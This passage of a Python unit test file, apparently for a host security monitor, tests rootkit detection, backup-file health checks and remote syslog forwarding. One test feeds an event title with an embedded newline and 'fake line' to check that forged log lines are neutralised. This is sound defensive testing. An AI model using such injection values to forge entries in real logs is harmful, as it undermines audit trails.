        with mock.patch.object(rootkit, "_read", lambda path: text):
            self.assertEqual(rootkit.covered_programs(), [4242])

    def test_each_problem_is_told_once(self):
        store, seen = Store(":memory:"), []
        with mock.patch.multiple(rootkit, hidden_programs=lambda: [], covered_programs=lambda: [], hidden_modules=lambda: ["evil"], hidden_ports=lambda: [], preloaded=lambda: [], foreign_modules=lambda: []):
            rootkit.quick(None, store, seen.append)
            rootkit.quick(None, store, seen.append)
        self.assertEqual([(s.kind, s.severity) for s in seen], [("rootkit", "critical")])


class Backups(unittest.TestCase):
    def test_states(self):
        with tempfile.TemporaryDirectory() as folder:
            cfg, store, seen = Config(backup_files=[f"{folder}/*.gz"]), Store(":memory:"), []
            check = lambda: backups.scan(cfg, store, seen.append)
            self.assertIn("no backup file", check())
            for day in range(5):
                path = Path(folder, f"{day}.gz")
                path.write_bytes(gzip.compress(NOISE))
                os.utime(path, (time.time() - day * 86400 - 60,) * 2)
            self.assertIn("working", check())
            for change, problem in ((b"\x1f\x8b" + NOISE[:500], "half the usual"), (b"", "empty"), (NOISE * 2, "cannot be read")):
                Path(folder, "0.gz").write_bytes(change)
                self.assertIn(problem, check())
            for path in Path(folder).iterdir():
                os.utime(path, (time.time() - 9 * 86400,) * 2)
            self.assertIn("9 days old", check())
            n = len(seen)
            check()
            self.assertEqual(len(seen), n)


class SecondMachine(unittest.TestCase):
    def test_everything_arrives_once_and_in_order(self):
        server = socket.create_server(("127.0.0.1", 0))
        self.addCleanup(server.close)
        got = []

        def listen():
            while True:
                try:
                    c, _ = server.accept()
                except OSError:
                    return
                data = c.makefile("rb")
                for _ in range(2):  # hangs up after two messages, like a machine that restarts
                    size = b""
                    while (b := data.read(1)) not in (b" ", b""):
                        size += b
                    if not size:
                        break
                    got.append(data.read(int(size)).decode())
                data.close()
                c.close()

        threading.Thread(target=listen, daemon=True).start()
        e = engine(remote_log=f"tcp://127.0.0.1:{server.getsockname()[1]}")
        e.process(Event("web", "sqli", "before it was set up", "medium", 1, "198.51.100.1"))
        remote = Remote(e.cfg, e.store)
        remote.send_new()
        for n in range(6):
            e.process(Event("web", "sqli", f"attack {n}\nfake line", "high", 1, f"198.51.100.{n + 2}"))
            for _ in range(20):
                try:
                    remote.send_new()
                    break
                except OSError:
                    remote.close()
            time.sleep(0.1)
        self.assertEqual([json.loads(g.split(" - ", 2)[2])["title"][:8] for g in got], [f"attack {n}" for n in range(6)])
        self.assertTrue(all(g.startswith("<83>1 20") and "\n" not in g for g in got))


if __name__ == "__main__":
    unittest.main()
